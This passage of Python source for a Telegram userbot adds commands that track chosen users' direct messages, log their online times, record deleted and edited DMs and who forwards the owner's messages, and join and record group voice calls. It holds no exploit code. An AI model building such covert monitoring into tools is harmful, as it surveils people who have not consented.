            media_type = "🖼️ Media"
        
        # Colorful professional format
        forward_text = (
            f"📩 **NEW DM RECEIVED** (Tracked)\n"
            f"{'═' * 35}\n\n"
            f"👤 **From:** {full_name}\n"
            f"🆔 **User ID:** `{user_id}`\n"
            f"📱 **Username:** {username_display}\n"
            f"🕒 **Time:** {msg_entry['formatted_time']}\n"
            f"{'─' * 35}\n\n"
        )
        
        # Add message text if present
        if message_text:
            forward_text += f"💬 **Message:**\n{message_text}\n\n"
        
        # Add media indicator
        if has_media:
            forward_text += f"📎 **Media Type:** {media_type}\n\n"
        
        forward_text += (
            f"{'─' * 35}\n"
            f"💡 **Reply using:** `/reply {user_id} <your message>`\n"
            f"🛑 **Stop tracking:** `/dm stop`\n"
            f"{'═' * 35}"
        )
        
        # Send to Saved Messages
        await client.send_message("me", forward_text)
        
        # If media present, forward it separately
        if has_media:
            try:
                await client.send_message(
                    "me",
                    file=event.media,
                    message=f"{media_type} **from:** {full_name} ({username_display})\n📅 {msg_entry['formatted_time']}"
                )
            except Exception as e:
                print(f"⚠️ Could not forward media: {e}")
        
        print(f"✅ Forwarded tracked DM from {full_name} (ID: {user_id}) to Saved Messages")
        
    except Exception as e:
        print(f"⚠️ Error in DM tracking handler: {e}")


# ====== NEW: /dm Command Handler - Start Tracking User DMs ======
@client.on(events.NewMessage(pattern=r'^/dm\s+(.+)$', outgoing=True))
async def handle_dm_track_command(event):
    """
    Start tracking a user's DM messages
    Usage: /dm <user_id or @username>
    Example: /dm 123456789
    Example: /dm @username
    """
    if not await is_owner(event):
        return
    
    user_identifier = event.pattern_match.group(1).strip()
    
    # Check if it's "stop" command
    if user_identifier.lower() == "stop":
        # This will be handled by separate handler
        return
    
    # Delete command message
    await event.delete()
    
    # Progress message
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🔍 Setting up DM tracking...\n{progress_bar(20)}"
    )
    
    try:
        # Resolve user
        target_user = None
        
        if user_identifier.startswith('@'):
            # Username provided
            try:
                target_user = await client.get_entity(user_identifier)
                await safe_edit(progress_msg, f"{YELLOW} 🔍 Found user {user_identifier}...\n{progress_bar(50)}")
            except Exception as e:
                await safe_edit(progress_msg, f"{RED} ❌ Could not find user: {user_identifier}\n\nError: {str(e)[:100]}")
                return
        else:
            # User ID provided
            try:
                user_id = int(user_identifier)
                target_user = await client.get_entity(user_id)
                await safe_edit(progress_msg, f"{YELLOW} 🔍 Found user with ID {user_id}...\n{progress_bar(50)}")
            except ValueError:
                await safe_edit(progress_msg, f"{RED} ❌ Invalid user ID: {user_identifier}")
                return
            except Exception as e:
                await safe_edit(progress_msg, f"{RED} ❌ Could not find user with ID: {user_identifier}\n\nError: {str(e)[:100]}")
                return
        
        if not target_user:
            await safe_edit(progress_msg, f"{RED} ❌ Could not resolve user: {user_identifier}")
            return
        
        # Get user details
        user_id = target_user.id
        username = getattr(target_user, 'username', None)
        first_name = getattr(target_user, 'first_name', None) or ""
        last_name = getattr(target_user, 'last_name', None) or ""
        full_name = f"{first_name} {last_name}".strip() or "Unknown"
        username_display = f"@{username}" if username else "No username"
        
        # Update progress
        await safe_edit(progress_msg, f"{YELLOW} 📋 Adding to tracking list...\n{progress_bar(80)}")
        
        # Add to tracking
        is_new = add_dm_tracking(user_id, username, first_name, last_name)
        
        # Get all tracked users for display
        all_tracked = get_all_tracked_users()
        
        # Create success message
        if is_new:
            status_emoji = "🆕"
            status_text = "**Started tracking**"
        else:
            status_emoji = "🔄"
            status_text = "**Already tracking** (updated info)"
        
        success_msg = (
            f"{GREEN} ✅ {status_emoji} **DM Tracking Active!**\n\n"
            f"{'═' * 40}\n\n"
            f"👤 **User:** {full_name}\n"
            f"🆔 **User ID:** `{user_id}`\n"
            f"📱 **Username:** {username_display}\n"
            f"{'─' * 40}\n\n"
            f"✅ **Status:** {status_text}\n"
            f"📬 **New messages from this user will be forwarded to Saved Messages**\n\n"
            f"{'─' * 40}\n\n"
            f"📊 **Currently tracking:** {len(all_tracked)} user(s)\n\n"
        )
        
        # Add list of all tracked users
        if all_tracked:
            success_msg += "📋 **Tracked Users:**\n"
            for i, tracked_user in enumerate(all_tracked[:10], 1):  # Show max 10
                tracked_name = f"{tracked_user.get('first_name', '')} {tracked_user.get('last_name', '')}".strip() or "Unknown"
                tracked_username = tracked_user.get('username', 'No username')
                if tracked_username != 'No username':
                    tracked_username = f"@{tracked_username}"
                success_msg += f"  {i}. {tracked_name} ({tracked_username})\n"
            
            if len(all_tracked) > 10:
                success_msg += f"  ... and {len(all_tracked) - 10} more\n"
        
        success_msg += (
            f"\n{'─' * 40}\n"
            f"💡 **Commands:**\n"
            f"  • `/dm <user_id/@username>` - Track another user\n"
            f"  • `/dm stop` - Stop ALL tracking\n"
            f"  • `/reply <user_id> <message>` - Reply to user\n"
            f"{'═' * 40}"
        )
        
        # Update message
        await safe_edit(progress_msg, success_msg)
        
        print(f"✅ Started DM tracking for {full_name} (ID: {user_id})")
        
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:150]}")
        print(f"⚠️ Error in /dm command: {e}")


# ====== NEW: /dm stop Command Handler - Stop All Tracking ======
@client.on(events.NewMessage(pattern=r'^/dm\s+stop$', outgoing=True))
async def handle_dm_stop_command(event):
    """
    Stop tracking all user DMs
    Usage: /dm stop
    """
    if not await is_owner(event):
        return
    
    # Delete command message
    await event.delete()
    
    # Progress message
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🛑 Stopping DM tracking...\n{progress_bar(30)}"
    )
    
    try:
        # Get current tracked users before removing
        all_tracked = get_all_tracked_users()
        tracked_count = len(all_tracked)
        
        # Update progress
        await safe_edit(progress_msg, f"{YELLOW} 🛑 Clearing tracking list...\n{progress_bar(60)}")
        
        # Remove all tracking
        remove_all_dm_tracking()
        
        # Update progress
        await safe_edit(progress_msg, f"{YELLOW} 🛑 Finalizing...\n{progress_bar(90)}")
        
        # Create success message
        if tracked_count > 0:
            success_msg = (
                f"{GREEN} ✅ **DM Tracking Stopped!**\n\n"
                f"{'═' * 40}\n\n"
                f"🛑 **Status:** All tracking disabled\n"
                f"📊 **Removed:** {tracked_count} user(s)\n\n"
                f"{'─' * 40}\n\n"
                f"ℹ️ **Info:**\n"
                f"• No more DM messages will be forwarded to Saved Messages\n"
                f"• You can start tracking again using `/dm <user_id/@username>`\n\n"
                f"{'─' * 40}\n\n"
            )
            
            # Show removed users (max 10)
            if all_tracked:
                success_msg += "📋 **Previously tracked users:**\n"
                for i, tracked_user in enumerate(all_tracked[:10], 1):
                    tracked_name = f"{tracked_user.get('first_name', '')} {tracked_user.get('last_name', '')}".strip() or "Unknown"
                    tracked_username = tracked_user.get('username', 'No username')
                    if tracked_username != 'No username':
                        tracked_username = f"@{tracked_username}"
                    success_msg += f"  {i}. {tracked_name} ({tracked_username})\n"
                
                if len(all_tracked) > 10:
                    success_msg += f"  ... and {len(all_tracked) - 10} more\n"
            
            success_msg += f"\n{'═' * 40}"
        else:
            success_msg = (
                f"{YELLOW} ℹ️ **No Active Tracking**\n\n"
                f"{'═' * 40}\n\n"
                f"🔍 **Status:** No users were being tracked\n\n"
                f"💡 **Tip:** Use `/dm <user_id/@username>` to start tracking\n\n"
                f"{'═' * 40}"
            )
        
        # Update message
        await safe_edit(progress_msg, success_msg)
        
        print(f"✅ Stopped DM tracking for {tracked_count} user(s)")
        
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:150]}")
        print(f"⚠️ Error in /dm stop command: {e}")


# ====== NEW: /reply Command Handler ======
@client.on(events.NewMessage(pattern=r'^/reply\s+(\d+|@\w+)\s+(.+)$', outgoing=True))
async def handle_reply_command(event):
    """
    Reply to users via their ID or username
    Usage: /reply <user_id or @username> <your message>
    Example: /reply 123456789 Hello there!
    Example: /reply @username Your message here
    """
    if not await is_owner(event):
        return
    
    # Extract user identifier and message
    user_identifier = event.pattern_match.group(1).strip()
    reply_message = event.pattern_match.group(2).strip()
    
    # Delete command message
    await event.delete()
    
    # Progress message
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 📤 Sending reply...\n{progress_bar(30)}"
    )
    
    try:
        # Resolve user
        target_user = None
        
        if user_identifier.startswith('@'):
            # Username provided
            try:
                target_user = await client.get_entity(user_identifier)
                await safe_edit(progress_msg, f"{YELLOW} 📤 Sending to {user_identifier}...\n{progress_bar(60)}")
            except Exception as e:
                await safe_edit(progress_msg, f"{RED} ❌ Could not find user: {user_identifier}\n\nError: {str(e)[:100]}")
                return
        else:
            # User ID provided
            try:
                user_id = int(user_identifier)
                target_user = await client.get_entity(user_id)
                await safe_edit(progress_msg, f"{YELLOW} 📤 Sending to User ID {user_id}...\n{progress_bar(60)}")
            except ValueError:
                await safe_edit(progress_msg, f"{RED} ❌ Invalid user ID: {user_identifier}")
                return
            except Exception as e:
                await safe_edit(progress_msg, f"{RED} ❌ Could not find user with ID: {user_identifier}\n\nError: {str(e)[:100]}")
                return
        
        if not target_user:
            await safe_edit(progress_msg, f"{RED} ❌ Could not resolve user: {user_identifier}")
            return
        
        # Send reply to user
        await client.send_message(target_user, reply_message)
        
        # Update progress
        await safe_edit(progress_msg, f"{GREEN} ✅ Reply sent! 100%\n{progress_bar(100)}")
        await asyncio.sleep(1)
        
        # Get user info for confirmation
        user_full_name = f"{getattr(target_user, 'first_name', '')} {getattr(target_user, 'last_name', '')}".strip() or "Unknown"
        user_username = f"@{target_user.username}" if target_user.username else "No username"
        
        # Delete progress and send confirmation
        await progress_msg.delete()
        
        confirmation_msg = (
            f"{GREEN} ✅ **Reply Sent Successfully!**\n\n"
            f"👤 **To:** {user_full_name}\n"
            f"📱 **Username:** {user_username}\n"
            f"🆔 **User ID:** `{target_user.id}`\n"
            f"{'─' * 35}\n"
            f"💬 **Your Message:**\n{reply_message}\n"
            f"{'─' * 35}\n"
            f"🕒 **Time:** {time.strftime('%Y-%m-%d %H:%M:%S')}"
        )
        
        await client.send_message(event.chat_id, confirmation_msg)
        
        print(f"✅ Reply sent to {user_full_name} (ID: {target_user.id})")
        
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ Error sending reply:\n\n{str(e)[:200]}")
        print(f"⚠️ Reply command error: {e}")

# ====== NEW: /msgstats Command - View Message Statistics ======
@client.on(events.NewMessage(pattern=r'^/msgstats\s*$', outgoing=True))
async def handle_msgstats_command(event):
    """
    View statistics of tracked incoming messages
    Shows count and recent messages
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    messages = load_incoming_messages()
    
    if not messages:
        await client.send_message(
            event.chat_id,
            f"{YELLOW} 📊 **Message Statistics**\n\n"
            f"No messages tracked yet.\n\n"
            f"💡 Messages will appear here once users start messaging you."
        )
        return
    
    # Count messages per user
    user_counts = {}
    for msg in messages:
        uid = msg['user_id']
        if uid not in user_counts:
            user_counts[uid] = {
                'count': 0,
                'name': f"{msg['first_name']} {msg['last_name']}".strip() or "Unknown",
                'username': msg['username']
            }
        user_counts[uid]['count'] += 1
    
    # Sort by count
    sorted_users = sorted(user_counts.items(), key=lambda x: x[1]['count'], reverse=True)
    
    # Build stats message
    stats_msg = (
        f"{GREEN} 📊 **Message Statistics**\n"
        f"{'═' * 35}\n\n"
        f"📬 **Total Messages:** {len(messages)}\n"
        f"👥 **Unique Users:** {len(user_counts)}\n\n"
        f"{'─' * 35}\n"
        f"**Top Senders:**\n\n"
    )
    
    # Show top 10 senders
    for idx, (uid, info) in enumerate(sorted_users[:10], 1):
        username_display = f"@{info['username']}" if info['username'] != "No username" else "No username"
        stats_msg += f"{idx}. **{info['name']}** ({username_display})\n   💬 {info['count']} messages\n\n"
    
    stats_msg += (
        f"{'═' * 35}\n"
        f"💡 Use `/reply <user_id> <message>` to respond"
    )
    
    await client.send_message(event.chat_id, stats_msg)


# ====== NEW: /forwards Command - View Forward Alerts ======
@client.on(events.NewMessage(pattern=r'^/forwards\s*$', outgoing=True))
async def handle_forwards_command(event):
    """
    View recent forward alerts
    Shows who forwarded your messages and where
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    alerts = load_forward_alerts()
    
    if not alerts:
        await client.send_message(
            event.chat_id,
            f"{YELLOW} 🚨 **Forward Alerts**\n\n"
            f"No forward activity detected yet.\n\n"
            f"💡 You will be notified when someone forwards your messages."
        )
        return
    
    # Get recent alerts (last 20)
    recent_alerts = sorted(alerts, key=lambda x: x['timestamp'], reverse=True)[:20]
    
    # Build alerts message
    alerts_msg = (
        f"{GREEN} 🚨 **Forward Alerts History**\n"
        f"{'═' * 35}\n\n"
        f"📊 **Total Forwards Detected:** {len(alerts)}\n"
        f"📅 **Showing Last:** {len(recent_alerts)} forwards\n\n"
        f"{'─' * 35}\n\n"
    )
    
    for idx, alert in enumerate(recent_alerts, 1):
        forwarder_name = alert['forwarder_name']
        forwarder_username = alert['forwarder_username']
        username_display = f"@{forwarder_username}" if forwarder_username != "No username" else "No username"
        to_chat = alert['to_chat_title']
        message_preview = alert['message_preview']
        timestamp = alert['formatted_time']
        
        alerts_msg += (
            f"**{idx}. Forward by {forwarder_name}**\n"
            f"   👤 {username_display}\n"
            f"   📍 To: {to_chat}\n"
            f"   💬 {message_preview}\n"
            f"   🕒 {timestamp}\n\n"
        )
    
    alerts_msg += (
        f"{'═' * 35}\n"
        f"💡 Real-time alerts are sent to Saved Messages"
    )
    
    await client.send_message(event.chat_id, alerts_msg)


# ====== NEW: /online Command - View User Online Times ======
@client.on(events.NewMessage(pattern=r'^/online(?:\s+@?([A-Za-z0-9_]+))?(?:\s+(\d+))?\s*$', outgoing=True))
async def handle_online_command(event):
    """
    View when a user was online
    Usage: /online @username [count]
    Usage: /online [count] - shows recent online activity of all users
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    username = event.pattern_match.group(1)
    count_str = event.pattern_match.group(2)
    
    # Default count
    count = 10
    if count_str:
        try:
            count = int(count_str)
            count = min(count, 50)  # Max 50
        except:
            count = 10
    
    times_data = load_user_online_times()
    
    if not times_data:
        await client.send_message(
            event.chat_id,
            f"{YELLOW} ⏰ **Online Time Tracker**\n\n"
            f"No online activity tracked yet.\n\n"
            f"💡 User online times will be tracked automatically."
        )
        return
    
    # If username provided, show that user's online times
    if username:
        # Find user by username
        target_user_data = None
        for user_id_str, user_data in times_data.items():
            if user_data['username'].lower() == username.lower() or user_data['username'].lower() == f"@{username.lower()}":
                target_user_data = user_data
                break
        
        if not target_user_data:
            await client.send_message(
                event.chat_id,
                f"{RED} ❌ No online activity found for @{username}\n\n"
                f"💡 This user may not have been online recently or username is incorrect."
            )
            return
        
        # Show user's online times
        user_name = f"{target_user_data['first_name']} {target_user_data['last_name']}".strip() or "Unknown"
        online_times = target_user_data['online_times'][-count:]  # Last N times
        
        online_msg = (
            f"{GREEN} ⏰ **Online Activity**\n"
            f"{'═' * 35}\n\n"
            f"👤 **User:** {user_name}\n"
            f"📱 **Username:** @{target_user_data['username']}\n"
            f"🆔 **User ID:** `{target_user_data['user_id']}`\n\n"
            f"📊 **Total Sessions:** {len(target_user_data['online_times'])}\n"
            f"📅 **Showing Last:** {len(online_times)} times\n\n"
            f"{'─' * 35}\n"
            f"**Recent Online Times:**\n\n"
        )
        
        for idx, time_entry in enumerate(reversed(online_times), 1):
            online_msg += f"{idx}. 🟢 {time_entry['formatted_time']}\n"
        
        online_msg += f"\n{'═' * 35}\n💡 Times are tracked when user comes online"
        
        await client.send_message(event.chat_id, online_msg)
    
    else:
        # Show all users' recent online activity
        all_online_events = []
        
        for user_id_str, user_data in times_data.items():
            user_name = f"{user_data['first_name']} {user_data['last_name']}".strip() or "Unknown"
            username_str = user_data['username']
            
            for time_entry in user_data['online_times']:
                all_online_events.append({
                    'user_name': user_name,
                    'username': username_str,
                    'user_id': user_data['user_id'],
                    'timestamp': time_entry['timestamp'],
                    'formatted_time': time_entry['formatted_time']
                })
        
        if not all_online_events:
            await client.send_message(
                event.chat_id,
                f"{YELLOW} ⏰ **Online Activity**\n\n"
                f"No online activity tracked yet."
            )
            return
        
        # Sort by most recent
        all_online_events.sort(key=lambda x: x['timestamp'], reverse=True)
        recent_events = all_online_events[:count]
        
        online_msg = (
            f"{GREEN} ⏰ **Recent Online Activity**\n"
            f"{'═' * 35}\n\n"
            f"📊 **Total Events:** {len(all_online_events)}\n"
            f"📅 **Showing Last:** {len(recent_events)}\n\n"
            f"{'─' * 35}\n\n"
        )
        
        for idx, event_data in enumerate(recent_events, 1):
            username_display = f"@{event_data['username']}" if event_data['username'] != "No username" else "No username"
            online_msg += (
                f"**{idx}. {event_data['user_name']}** ({username_display})\n"
                f"   🟢 {event_data['formatted_time']}\n\n"
            )
        
        online_msg += (
            f"{'═' * 35}\n"
            f"💡 Use `/online @username` to see specific user's history"
        )
        
        await client.send_message(event.chat_id, online_msg)


# ====== NEW: /debugtrack Command - Debug tracking status ======
@client.on(events.NewMessage(pattern=r'^/debugtrack\s*$', outgoing=True))
async def handle_debugtrack_command(event):
    """
    Debug command to check tracking status
    Shows current tracked data counts
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    # Load all tracking data
    forwards = load_forward_alerts()
    online_times = load_user_online_times()
    incoming = load_incoming_messages()
    
    # Count stats
    total_forwards = len(forwards)
    total_users_tracked = len(online_times)
    total_online_events = sum(len(user_data.get('online_times', [])) for user_data in online_times.values())
    total_incoming = len(incoming)
    
    debug_msg = (
        f"{GREEN} 🔍 **Tracking Debug Info**\n"
        f"{'═' * 35}\n\n"
        f"📊 **Current Status:**\n\n"
        f"🚨 **Forward Alerts:** {total_forwards}\n"
        f"⏰ **Users Tracked:** {total_users_tracked}\n"
        f"⏰ **Total Online Events:** {total_online_events}\n"
        f"📬 **Incoming Messages:** {total_incoming}\n\n"
        f"{'─' * 35}\n"
        f"**Recent Activity:**\n\n"
    )
    
    # Show recent forwards
    if forwards:
        recent_fwd = forwards[-1]
        debug_msg += f"Last Forward: {recent_fwd['forwarder_name']} at {recent_fwd['formatted_time']}\n\n"
    else:
        debug_msg += "No forwards detected yet\n\n"
    
    # Show recent online
    if online_times:
        recent_online_users = []
        for user_id, user_data in online_times.items():
            if user_data.get('online_times'):
                last_online = user_data['online_times'][-1]
                recent_online_users.append({
                    'name': f"{user_data['first_name']} {user_data['last_name']}".strip(),
                    'time': last_online['formatted_time']
                })
        
        if recent_online_users:
            # Sort by most recent
            recent_online_users.sort(key=lambda x: x['time'], reverse=True)
            debug_msg += f"Last Online: {recent_online_users[0]['name']} at {recent_online_users[0]['time']}\n\n"
        else:
            debug_msg += "No online activity yet\n\n"
    else:
        debug_msg += "No online activity tracked yet\n\n"
    
    debug_msg += (
        f"{'═' * 35}\n"
        f"💡 **Tips:**\n"
        f"• Forward tracking works when users forward YOUR messages\n"
        f"• Online tracking happens when users send messages or come online\n"
        f"• Use `/forwards` and `/online` to view full history"
    )
    
    await client.send_message(event.chat_id, debug_msg)


# ====== NEW: /dmstatus Command - View DM Monitoring Status ======
@client.on(events.NewMessage(pattern=r'^/dmstatus\s*$', outgoing=True))
async def handle_dmstatus_command(event):
    """
    View DM monitoring status and statistics
    Shows tracked messages, deleted messages, warnings, blocks
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    # Load all DM monitoring data
    history = load_dm_message_history()
    warnings = load_dm_deletion_warnings()
    blocked_users = load_dm_blocked_users()
    
    # Calculate statistics
    total_users = len(history)
    total_messages = sum(len(user_data.get("messages", [])) for user_data in history.values())
    total_deleted = 0
    total_edited = 0
    
    for user_data in history.values():
        for msg in user_data.get("messages", []):
            if not msg.get("checked", True):
                total_deleted += 1
            if msg.get("edited", False):
                total_edited += 1
    
    total_warnings = sum(w.get("attempts", 0) for w in warnings.values())
    total_blocked = len(blocked_users)
    
    status_msg = (
        f"{GREEN} 🔍 **DM Monitoring Status**\n"
        f"{'═' * 35}\n\n"
        f"📊 **Statistics:**\n\n"
        f"👥 **Users Tracked:** {total_users}\n"
        f"💬 **Messages Tracked:** {total_messages}\n"
        f"🗑️ **Deleted Messages:** {total_deleted}\n"
        f"📝 **Edited Messages:** {total_edited}\n"
        f"⚠️ **Warnings Issued:** {total_warnings}\n"
        f"🚫 **Users Blocked:** {total_blocked}\n\n"
        f"{'─' * 35}\n"
        f"⚙️ **Settings:**\n\n"
        f"⏱️ **Check Interval:** {DM_MONITOR_INTERVAL} seconds\n"
        f"🧹 **History Cleanup:** {DM_HISTORY_CLEANUP_HOURS} hours\n\n"
        f"{'═' * 35}\n"
        f"💡 **Features:**\n"
        f"• Auto-track all incoming DM messages\n"
        f"• Detect deleted messages every {DM_MONITOR_INTERVAL}s\n"
        f"• Detect message edits (silent alert)\n"
        f"• Warning system for notification deletion\n"
        f"• Auto-block after 2nd warning deletion\n"
        f"• Auto-cleanup history after {DM_HISTORY_CLEANUP_HOURS}h"
    )
    
    # Show recent deletions if any
    if total_deleted > 0:
        status_msg += f"\n\n{'─' * 35}\n**Recent Deletions:**\n\n"
        
        recent_deletions = []
        for user_data in history.values():
            for msg in user_data.get("messages", []):
                if not msg.get("checked", True):
                    recent_deletions.append({
                        "user": f"{user_data['first_name']} {user_data['last_name']}".strip() or "Unknown",
                        "username": user_data['username'],
                        "text": msg['text'][:50],
                        "time": msg['formatted_time']
                    })
        
        recent_deletions = sorted(recent_deletions, key=lambda x: x['time'], reverse=True)[:5]
        
        for idx, deletion in enumerate(recent_deletions, 1):
            username_display = f"@{deletion['username']}" if deletion['username'] != "No username" else "No username"
            status_msg += f"{idx}. {deletion['user']} ({username_display})\n   💬 {deletion['text']}...\n"
    
    await client.send_message(event.chat_id, status_msg)


# ====== NEW: /dmclean Command - Manually clean DM history ======
@client.on(events.NewMessage(pattern=r'^/dmclean\s*$', outgoing=True))
async def handle_dmclean_command(event):
    """
    Manually trigger DM history cleanup
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    history = load_dm_message_history()
    
    if not history:
        await client.send_message(
            event.chat_id,
            f"{YELLOW} 🧹 **DM History Clean**\n\n"
            f"No DM history to clean."
        )
        return
    
    cutoff_time = time.time() - (DM_HISTORY_CLEANUP_HOURS * 3600)
    cleaned_count = 0
    total_before = sum(len(user_data.get("messages", [])) for user_data in history.values())
    
    for user_key, user_data in list(history.items()):
        messages = user_data.get("messages", [])
        new_messages = [msg for msg in messages if msg.get("timestamp", 0) > cutoff_time]
        
        removed = len(messages) - len(new_messages)
        if removed > 0:
            cleaned_count += removed
            user_data["messages"] = new_messages
            
            if not new_messages:
                del history[user_key]
    
    if cleaned_count > 0:
        save_dm_message_history(history)
    
    total_after = sum(len(user_data.get("messages", [])) for user_data in history.values())
    
    clean_msg = (
        f"{GREEN} 🧹 **DM History Cleanup Complete**\n"
        f"{'═' * 35}\n\n"
        f"📊 **Before:** {total_before} messages\n"
        f"🗑️ **Removed:** {cleaned_count} old messages\n"
        f"📊 **After:** {total_after} messages\n\n"
        f"⏰ **Cutoff:** Messages older than {DM_HISTORY_CLEANUP_HOURS}h"
    )
    
    await client.send_message(event.chat_id, clean_msg)



# ====== GRAMMAR CORRECTION COMMANDS ======
@client.on(events.NewMessage(pattern=r'^/grammar\s+(on|edit|off)$', outgoing=True))
async def cmd_grammar(event):
    """
    Grammar correction toggle
    /grammar on - Delete and resend corrected message
    /grammar edit - Edit message after sending
    /grammar off - Disable grammar correction
    """
    mode = event.pattern_match.group(1).lower()
    
    settings = load_grammar_settings()
    
    if mode == "off":
        settings["enabled"] = False
        settings["mode"] = "off"
        save_grammar_settings(settings)
        await event.edit("✅ **Grammar correction disabled**")
    elif mode == "on":
        settings["enabled"] = True
        settings["mode"] = "on"
        save_grammar_settings(settings)
        await event.edit("✅ **Grammar correction enabled** (Delete & Resend mode)\n\n"
                        "💡 All your messages will be automatically corrected and resent.\n"
                        "🔄 Original message will be deleted and replaced with corrected version.")
    elif mode == "edit":
        settings["enabled"] = True
        settings["mode"] = "edit"
        save_grammar_settings(settings)
        await event.edit("✅ **Grammar correction enabled** (Silent Edit mode)\n\n"
                        "💡 All your messages will be sent first, then automatically edited with corrections.\n"
                        "✏️ Messages will be silently corrected without deletion.")


# ====== FONT STYLING COMMANDS ======
@client.on(events.NewMessage(pattern=r'^/font\s+style$', outgoing=True))
async def cmd_font_styles(event):
    """Show available font styles"""
    styles_text = get_font_styles_list()
    await event.edit(styles_text)


@client.on(events.NewMessage(pattern=r'^/font\s+On\s+(.+)$', outgoing=True))
async def cmd_font_on(event):
    """Enable font styling"""
    style_name = event.pattern_match.group(1).strip().lower()
    
    if style_name not in FONT_STYLES:
        available = ", ".join(FONT_STYLES.keys())
        await event.edit(f"❌ **Invalid font style!**\n\n"
                        f"Available styles: {available}\n\n"
                        f"Use `/font style` to see examples.")
        return
    
    settings = load_font_settings()
    settings["enabled"] = True
    settings["style"] = style_name
    save_font_settings(settings)
    
    style_display_name = FONT_STYLES[style_name]["name"]
    sample_text = apply_font_style("Font styling enabled!", style_name)
    
    await event.edit(f"✅ **Font styling enabled!**\n\n"
                    f"📝 Style: **{style_display_name}**\n"
                    f"✨ Sample: {sample_text}\n\n"
                    f"💡 All your messages will now use this font style.")


@client.on(events.NewMessage(pattern=r'^/font\s+off$', outgoing=True))
async def cmd_font_off(event):
    """Disable font styling"""
    settings = load_font_settings()
    settings["enabled"] = False
    settings["style"] = None
    save_font_settings(settings)
    
    await event.edit("✅ **Font styling disabled**\n\n"
                    "💡 Messages will be sent in normal font.")


# ====== VOICE CALL RECORDING COMMANDS ======

@client.on(events.NewMessage(pattern=r'^/join\s+vc\s+(.+)$', outgoing=True))
async def cmd_join_vc(event):
    """
    Join voice call in a group/channel
    Usage: /join vc <group/channel link or @username>
    """
    if pytgcalls_client is None:
        await event.edit("❌ **Voice call feature not available**\n\n"
                        "⚠️ py-tgcalls library is not installed or not compatible.")
        return
    
    if not await is_owner(event):
        return
    
    group_link = event.pattern_match.group(1).strip()
    
    # Delete command message
    await event.delete()
    
    # Progress message
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 📞 Processing request...\n{progress_bar(10)}"
    )
    
    try:
        # Parse group link
        await safe_edit(progress_msg, f"{YELLOW} 🔍 Parsing group link...\n{progress_bar(30)}")
        
        chat_identifier = await parse_group_link(group_link)
        
        if not chat_identifier:
            await safe_edit(progress_msg, f"{RED} ❌ Invalid group/channel link!\n\n"
                           f"📋 **Supported formats:**\n"
                           f"• t.me/groupname\n"
                           f"• @groupname\n"
                           f"• Chat ID")
            return
        
        # Get chat entity
        await safe_edit(progress_msg, f"{YELLOW} 🔍 Resolving chat...\n{progress_bar(50)}")
        
        try:
            chat = await client.get_entity(chat_identifier)
            chat_id = chat.id
            chat_title = getattr(chat, 'title', getattr(chat, 'username', 'Unknown Chat'))
        except Exception as e:
            await safe_edit(progress_msg, f"{RED} ❌ Could not find chat!\n\n"
                           f"Error: {str(e)[:150]}\n\n"
                           f"💡 Make sure you're a member of the chat.")
            return
        
        # Check if VC is active
        await safe_edit(progress_msg, f"{YELLOW} 🔍 Checking for active voice call...\n{progress_bar(70)}")
        
        vc_active, call_info = await check_voice_call_active(client, chat_id)
        
        if not vc_active:
            await safe_edit(progress_msg, f"{YELLOW} ⚠️ **No Active Voice Call**\n\n"
                           f"📱 **Chat:** {chat_title}\n"
                           f"🆔 **Chat ID:** `{chat_id}`\n\n"
                           f"❌ There is no active voice call in this chat.\n\n"
                           f"💡 **Tip:** Start a voice call in the group first, then use this command.")
            return
        
        # Join the voice call
        await safe_edit(progress_msg, f"{YELLOW} 📞 Joining voice call...\n{progress_bar(90)}")
        
        try:
            # Join the group call with audio stream
            await pytgcalls_client.join_group_call(
                chat_id,
                AudioPiped(''),  # Empty audio stream for now
                stream_type=StreamType().pulse_stream
            )
            
            # Track the session
            add_vc_session(chat_id, chat_title)
            
            # Success message
            success_msg = (
                f"{GREEN} ✅ **Joined Voice Call Successfully!**\n\n"
                f"{'═' * 40}\n\n"
                f"📱 **Chat:** {chat_title}\n"
                f"🆔 **Chat ID:** `{chat_id}`\n"
                f"📞 **Status:** Connected to voice call\n"
                f"🎙️ **Recording:** Not started\n\n"
                f"{'─' * 40}\n\n"
                f"💡 **Next Steps:**\n"
                f"• Use `/record` to start recording\n"
                f"• Use `/stop vc` to stop recording and leave\n\n"
                f"{'═' * 40}\n"
                f"🕐 **Joined at:** {time.strftime('%Y-%m-%d %H:%M:%S')}"
            )
            
            await safe_edit(progress_msg, success_msg)
            
            # Send confirmation to Saved Messages
            await client.send_message(
                "me",
                f"📞 **Voice Call Joined**\n\n"
                f"✅ Successfully joined voice call in **{chat_title}**\n"
                f"🆔 Chat ID: `{chat_id}`\n"
                f"🕐 Time: {time.strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                f"💡 Use `/record` to start recording"
            )
            
            print(f"✅ Joined VC in {chat_title} (ID: {chat_id})")
            
        except AlreadyJoinedError:
            await safe_edit(progress_msg, f"{YELLOW} ⚠️ **Already In Voice Call**\n\n"
                           f"📱 **Chat:** {chat_title}\n\n"
                           f"You're already in this voice call.\n\n"
                           f"💡 Use `/record` to start recording or `/stop vc` to leave.")
        except GroupCallNotFound:
            await safe_edit(progress_msg, f"{RED} ❌ **Voice Call Not Found**\n\n"
                           f"The voice call may have ended. Please try again.")
        except Exception as e:
            await safe_edit(progress_msg, f"{RED} ❌ **Failed to join voice call**\n\n"
                           f"Error: {str(e)[:200]}")
            print(f"VC join error: {e}")
    
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ **Error:**\n\n{str(e)[:300]}")
        print(f"Join VC command error: {e}")


@client.on(events.NewMessage(pattern=r'^/record\s*$', outgoing=True))
async def cmd_record_vc(event):
    """
    Start recording the active voice call
    Usage: /record
    """
    if pytgcalls_client is None:
        await event.edit("❌ Voice call feature not available")
        return
    
